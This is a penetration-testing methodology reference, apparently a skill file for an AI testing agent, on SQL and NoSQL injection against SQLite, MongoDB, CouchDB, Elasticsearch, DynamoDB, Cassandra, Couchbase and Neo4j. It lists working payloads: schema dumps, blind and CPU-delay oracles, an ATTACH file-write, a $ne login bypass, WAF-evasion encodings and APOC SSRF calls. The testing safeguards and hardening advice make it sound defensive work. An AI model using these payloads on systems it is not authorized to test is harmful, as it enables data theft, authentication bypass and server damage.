# SQLite as a Backend DBMS, and NoSQL Beyond Operator Injection

Covers **SQLite behind a server** (Flask/Django/Rails/Express/Go apps, mobile backends, desktop-embedded web UIs) and **pipeline-/query-DSL-level NoSQL** (MongoDB aggregation, CouchDB, Elasticsearch). SQLite as client-side Web SQL and MongoDB `$ne/$gt/$regex/$where` are in `dbms-specific.md`.

## SQLite server-side

**Fingerprint**: errors prefixed `SQLITE_ERROR`/`sqlite3.OperationalError`/`near "…": syntax error`, `unrecognized token`; `SELECT sqlite_version()`; the schema table `sqlite_master` (`name`, `sql`, `type`, `tbl_name`). Comments: `--`, `/* */`. No `SLEEP`, no `INFORMATION_SCHEMA`, concatenation with `||`, `LIKE` is case-insensitive for ASCII by default, `GLOB` is case-sensitive and uses `*`/`?`.

**Extraction primitives**
- **UNION**: match column count with `ORDER BY n`; SQLite is dynamically typed, so type mismatches rarely stop a UNION (use `NULL`).
- **Schema**: `UNION SELECT sql,NULL FROM sqlite_master` returns `CREATE TABLE` statements with all column names in one go; `group_concat(name)` flattens rows into one value.
- **Boolean**: `CASE WHEN (<cond>) THEN 1 ELSE 0 END`, with `substr(x,i,1)`, `unicode(substr(...))`, `instr()`, `hex()`.
- **Error**: `abs(-9223372036854775808)` raises an integer overflow error on a true branch (`CASE WHEN (<cond>) THEN abs(-9223372036854775808) ELSE 1 END`); useful when only error vs non-error is visible.
- **Time**: no sleep; use a bounded CPU delay on the true branch: `CASE WHEN (<cond>) THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(<N>)))) ELSE 1 END` with a small `N` calibrated to 1–2 s on a lab replica (`RANDOMBLOB(1000000000)`-sized payloads degrade the server; cap at the smallest N that produces a measurable difference and never loop).
- **Stacked queries** depend on the driver call, not on SQLite: `sqlite3_exec`, PHP `SQLite3::exec`, and some Go/Node wrappers allow `;`; Python `sqlite3.execute()` accepts only one statement (use `executescript` check), Rails/ActiveRecord usually single-statement. Test `;SELECT 1` vs error before planning anything that needs stacking.
- **Write primitives (gated)**: `ATTACH DATABASE '<path>' AS x; CREATE TABLE x.t(c TEXT); INSERT INTO x.t VALUES('<content>');` writes a new SQLite file at an attacker-chosen path — a file-write primitive (webroot/template/`.py` autoload) that needs stacked queries and write permission. Treat as a state change with an approved gate, a harmless filename in an agreed directory and `record_cleanup`; `load_extension()` is disabled by default (and `readfile`/`writefile` exist only in the CLI), so do not expect them.
- **Negative control**: the same payload against a field known to be bound returns the literal text.

Client-side Web SQL (`openDatabase`): `dbms-specific.md`.

## MongoDB — aggregation-pipeline and server-JS injection

Operator injection (`{"$ne":…}`) is in `dbms-specific.md`. Pipeline injection arises when the app builds a pipeline from client JSON (`req.body.pipeline`, a `filter`/`sort`/`groupBy` object spread into stages) or concatenates a JSON string.

| Stage / operator | What it reaches | Notes and gating |
|---|---|---|
| `$match` with attacker-chosen operators | filter logic | `$ne`, `$gt`, `$in`, `$regex`, `$expr` (compare fields to each other/aggregation expressions) |
| `$lookup` (`from`, `localField`, `foreignField`, `as`; pipeline form) | **other collections** in the same database | read-only join: proves cross-collection read; use a collection that holds your own fixture (or only collection *names/counts*) |
| `$unionWith` | appends another collection's documents | same as `$lookup` |
| `$group`/`$project` with `$substr`, `$cond`, `$regexMatch`, `$toString` | boolean/char extraction of hidden fields | blind oracle without `$where` |
| `$function` / `$accumulator` (4.4+), `$where`, `mapReduce` | server-side JavaScript | arithmetic proof `function(){return 1337*1}`; disabled when `security.javascriptEnabled=false` (or `--noscripting`) — state which mode you observed |
| `$merge`, `$out` | **writes** to a collection | state change: needs an approved gate, an owned destination collection name and a cleanup row; never write to an existing collection |
| `$sort`/`$limit`/`$skip` with user-controlled field names | sort-order boolean oracle | field-name oracle via sort differential |

Probe order: (1) can you submit an object where a scalar was expected (JSON body, `qs` bracket syntax `a[$ne]=x`, `a[$regex]=^a`); (2) does the app expose pipeline stages (`$` keys) or only field filters; (3) read-only differential first; (4) only then `$lookup`/`$function` with an arithmetic or own-fixture marker.

Hardening to compare against: allow-list field names/operators, reject keys starting with `$`, schema validation, `sanitize-mongo`-style filters, javascript disabled, least-privilege DB user.

## CouchDB

- **`_find` selectors** (`POST /<db>/_find`) accept `$or`, `$regex`, `$gt`, `$exists`: the same operator-injection shape and blind `$regex` extraction apply to a selector object passed from the client.
- **Surface endpoints reachable through an injected path/URL**: `/_all_dbs`, `/_users`, `/_all_docs`, `/_utils` (Fauxton); design documents with JavaScript `map`/`reduce`/validate functions execute server-side if you can write one (admin).
- **Version-specific**: unauthenticated or default-admin Couch ("Admin Party", pre-3.0 defaults) is a configuration finding on its own; check the version and `GET /` before concluding.

## Elasticsearch / OpenSearch

- **`query_string` / `simple_query_string`** from user text: Lucene syntax (`field:value`, `*`, `?`, `AND/OR`, `_exists_:field`, `[a TO z]` ranges, `/regex/`) lets users search fields they should not and run expensive regexes (a ReDoS-class cost — keep patterns short and bounded). Probe: `*`, `_exists_:password`, `field:*`.
- **Index/path injection**: a user-controlled index name or path segment in `/<index>/_search` reaches other indices (`*`, `_all`, `-pattern`), cluster endpoints (`_cat/indices`, `_mapping`, `_settings`) or document ids; confirm with a harmless read (`_cat/indices` count) on an in-scope cluster.
- **Query DSL injection**: user JSON merged into the request body can add `script`/`script_fields` (Painless) or `runtime_mappings` where scripting is enabled, `_source` filtering to reveal hidden fields, and `terms` lookup against other indices. Prove with `script_fields` arithmetic only when scripting is on; otherwise report the reachable index/field exposure.
- **A role or filter that hides documents, and `aggs` you can send**: `skill_ref('internal-methodology', 'databases-redis-mongo-elastic')` § OpenSearch: an aggregation that reads past document-level security.

## DynamoDB (PartiQL and FilterExpression)

DynamoDB PartiQL injection arises when the app concatenates a value into a statement (`SELECT * FROM "Users" WHERE username = '<input>'`) instead of binding with a parameter placeholder. The statement is SQL-shaped, so `' OR '1'='1` and comment variants (`--`) follow the SQL boolean pattern; `SELECT`/`UPDATE`/`DELETE` support in PartiQL depends on the SDK call (ExecuteStatement vs BatchExecuteStatement) and table permissions of the role the app uses. Blind channels are error-based and response-shape based; there is no sleep or OOB primitive in PartiQL, so confirm with paired true/false predicates (`username = 'x' OR '1'='1` vs `'1'='2`) on an endpoint where a match and no-match differ. FilterExpression injection is different: JSON body fields such as `FilterExpression`, `KeyConditionExpression`, `ProjectionExpression` or `UpdateExpression` built from client input let the caller add conditions, read attributes the API meant to hide (ProjectionExpression), or update fields the UI never offered (UpdateExpression `SET role = :r`). Probe: send the expression keys only when the server echoes DynamoDB error messages (`ValidationException`, `ExpressionAttributeValues contains invalid key`) and compare with a control request; read only your own fixture records. Hardening: bound parameters with `?` and `Parameter` values, allow-list expression keys and attribute names, least-privilege IAM on the table.

## Cassandra CQL

CQL is SQL-shaped; concatenation into a CQL statement instead of `session.prepare()` with bound values permits the same quote/boolean escape. Because Cassandra has no `SLEEP` or OOB function, detection is boolean or error based:

```
username: ' OR '1'='1' ALLOW FILTERING --
username: 'x' OR token(username) > token('a') ALLOW FILTERING --
```

`ALLOW FILTERING` is itself a sign the query was not designed for the predicate; a query that accepts it and returns rows across a partition is the proof. Try `OR 1=1`, quote-balance errors naming the CQL parser, and `token()` comparisons as a bad-row oracle. No blind time channel exists unless a user-defined function is installed where the app can call it; do not assume one. Bound statements are the control that should return the literal text.

## Couchbase N1QL

N1QL is SQL-like over JSON documents; concatenated queries accept `' OR '1'='1`, parenthesis closure and `UNION` where the query service allows it. When the bucket is queried through a rich API (Rest API/`/query/service`), probe the request's `statement` parameter directly only if the endpoint exposes it; more commonly the app passes a user value into a N1QL string. Error messages name `N1QL`/`syntax error` and position offsets; paired true/false predicates and `META().id` enumeration are the read channels. As with CouchDB, a bucket with no authentication or a default admin reachable through an injected base URL is a configuration finding to record before payload work.

## Neo4j (Cypher and APOC)

Cypher concatenation (`session.run(f"MATCH (u:User {{name: '{name}'}}) RETURN u")`) is injected by closing the quote and adding `RETURN`, `UNION`, `MATCH` or comments (`//`):

```
name = x'}) RETURN u UNION MATCH (u:User) RETURN u //
name = x' OR 1=1 // 
```

A union returns rows across labels the endpoint only meant to query; compare object identities and property keys with the normal match. When `apoc.*` procedures are enabled (`dbms.security.procedures.unrestricted` or the default allow-list), injection can reach:
- `CALL apoc.load.json('http://<your-listener>/…')` — SSRF/external fetch,
- `CALL apoc.cypher.run("…", {})` — runs a query built dynamically from a string,
- `CALL dbms.security.listUsers()` or `CALL db.labels()` / `CALL db.schema.visualization()` — user/label enumeration on misconfigured instances.

Only call one procedure per probe with a harmless marker or listener URL in scope; an OUT-OF-BAND host outside the engagement is a scope gate. Parameterized Cypher (`$name`) is the control. Record whether the connection role is admin/read-only from the responses.

## Operator alternatives and resolver-level injection

When `$ne`/`$gt` is filtered on MongoDB-style stores, alternative operators reach the same result: `$nin` (not in), `$exists: false`, `$type`, `$not` wrapping another operator (`{"field":{"$not":{"$eq":"v"}}}`), and `$expr` comparisons (`{"$expr":{"$ne":["$password","wrong"]}}`). Try both a dotted key and a nested object (`{"a.b":"c"}` versus `{"a":{"b":"c"}}`) because sanitizers often strip one form, array vs object operator wrapping (`["$or", ...]`), `$regex` with `$options: "i"` where a case-sensitive filter exists, and URL-encoded brackets (`username%5B%24ne%5D=x`) or double encoding against a WAF in front of a JSON parser.

A frequent chained vector is a GraphQL resolver handing its input object straight to a NoSQL filter: introspect `__schema`/`__type` for input objects that accept arbitrary JSON (`UserFilter`), then send `{"input":{"username":"admin","password":{"$ne":""}}}`. The same operator shapes apply to any ODM accepting raw filter objects; the control is a scalar where an object was expected. With explicit authorization, DoS shapes (`$where` infinite loop, catastrophic `$regex`, huge `$in`, chained `$lookup`) are only probed after the read/operator finding is settled, never as exploration.

## Completion

SQLite: dialect proof (`sqlite_version()` or schema read from your own scope), the extraction channel used, stacking verdict per driver, and any write primitive left unused or gated. NoSQL: the exact stage/operator/path reached, the control request, whether server JS is enabled, and the cleanup of any collection created.
